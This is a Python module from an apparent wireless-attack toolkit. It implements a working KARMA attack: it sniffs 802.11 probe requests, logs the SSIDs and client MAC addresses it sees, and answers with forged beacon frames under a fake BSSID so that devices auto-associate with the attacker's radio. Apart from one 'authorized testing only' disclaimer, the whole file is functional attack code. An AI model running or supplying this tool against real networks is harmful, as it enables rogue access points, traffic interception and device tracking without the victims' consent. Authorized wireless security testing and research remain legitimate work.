"""
NetRecon — KARMA Attacker
Passively sniffs 802.11 Probe Request frames and responds with fake
Beacon frames announcing each requested SSID, causing pre-WPA3 devices
to auto-associate with the attacker's radio.

⚠️  Educational/authorized testing only.
"""

from __future__ import annotations

import threading
import time
from pathlib import Path
from typing import Callable, Optional

from netrecon.utils.console import console


class KARMAAttacker:
    """Sniff probe requests and respond with fake beacons.

    Usage::

        karma = KARMAAttacker(interface="wlan0mon",
                              session_dir="output/sessions/karma01")
        karma.start()
        time.sleep(60)
        karma.stop()
        print(karma.get_probed_ssids())
    """

    def __init__(
        self,
        interface:   str,
        session_dir: str = "output/sessions/karma",
        on_probe:    Optional[Callable[[str, str], None]] = None,
        open_only:   bool = True,
    ):
        """
        Args:
            interface:   Monitor-mode interface (e.g. ``"wlan0mon"``).
            session_dir: Directory to save probed SSID log.
            on_probe:    Callback called with ``(ssid, client_mac)`` per probe.
            open_only:   Only respond to probes for open (unencrypted) networks.
                         WPA-tagged probes are more complex and skipped by default.
        """
        self.interface   = interface
        self.session_dir = Path(session_dir)
        self.open_only   = open_only
        self.on_probe    = on_probe

        self.session_dir.mkdir(parents=True, exist_ok=True)
        self._ssid_log:   dict[str, str] = {}   # ssid → first_seen_time
        self._running     = False
        self._sniffer     = None

    # ── Lifecycle ─────────────────────────────────────────────────────────────

    def start(self) -> None:
        """Begin sniffing probe requests in a background thread."""
        self._running = True
        threading.Thread(
            target=self._sniff_loop, daemon=True, name="karma-sniffer"
        ).start()

    def stop(self) -> None:
        """Stop sniffing and save the probe log."""
        self._running = False
        if self._sniffer:
            try:
                self._sniffer.stop()
            except Exception:
                pass
        self._save_log()

    def get_probed_ssids(self) -> list[dict]:
        """Return list of ``{ssid, first_seen}`` dicts."""
        return [{"ssid": s, "first_seen": t} for s, t in self._ssid_log.items()]

    def probe_count(self) -> int:
        return len(self._ssid_log)

    # ── Internals ─────────────────────────────────────────────────────────────

    def _sniff_loop(self) -> None:
        try:
            from scapy.all import AsyncSniffer
            self._sniffer = AsyncSniffer(
                iface=self.interface,
                filter="type mgt subtype probe-req",
                prn=self._handle_probe,
                store=False,
            )
            self._sniffer.start()
            while self._running:
                time.sleep(0.5)
            self._sniffer.stop()
        except Exception as e:
            console.print(f"[warning]  ⚠ KARMA sniffer error: {e}[/warning]")

    def _handle_probe(self, pkt) -> None:
        """Callback for each captured probe request frame."""
        try:
            from scapy.all import Dot11ProbeReq, Dot11
            if not pkt.haslayer(Dot11ProbeReq):
                return
            ssid = pkt[Dot11ProbeReq].info
            if isinstance(ssid, bytes):
                ssid = ssid.decode("utf-8", errors="ignore").strip()
            if not ssid:   # wildcard probe — skip
                return

            client_mac = pkt[Dot11].addr2 or "?"
            ts = time.strftime("%H:%M:%S")

            if ssid not in self._ssid_log:
                self._ssid_log[ssid] = ts
                console.print(
                    f"[bright_cyan]  📡 KARMA Probe:[/bright_cyan]  "
                    f"[bold]{ssid}[/bold]  [dim]{client_mac}[/dim]"
                )

            if self.on_probe:
                self.on_probe(ssid, client_mac)

            self._send_fake_beacon(ssid, client_mac)
        except Exception:
            pass

    def _send_fake_beacon(self, ssid: str, client_mac: str) -> None:
        """Craft and send a fake Beacon frame for the requested SSID."""
        try:
            from scapy.all import (
                RadioTap, Dot11, Dot11Beacon, Dot11Elt, sendp
            )
            dot11 = Dot11(
                type=0, subtype=8,
                addr1="ff:ff:ff:ff:ff:ff",   # broadcast
                addr2="00:11:22:33:44:55",   # fake BSSID
                addr3="00:11:22:33:44:55",
            )
            beacon = Dot11Beacon(cap="ESS")
            essid  = Dot11Elt(ID="SSID",     info=ssid.encode())
            rates  = Dot11Elt(ID="Rates",    info=b"\x82\x84\x8b\x96\x0c\x12\x18\x24")
            dsset  = Dot11Elt(ID="DSset",    info=b"\x06")   # channel 6

            frame = RadioTap() / dot11 / beacon / essid / rates / dsset
            sendp(frame, iface=self.interface, verbose=False, count=2)
        except Exception:
            pass

    def _save_log(self) -> None:
        log_file = self.session_dir / "probed_ssids.txt"
        try:
            lines = [f"{ts}  {ssid}" for ssid, ts in self._ssid_log.items()]
            log_file.write_text("\n".join(lines))
        except Exception:
            pass
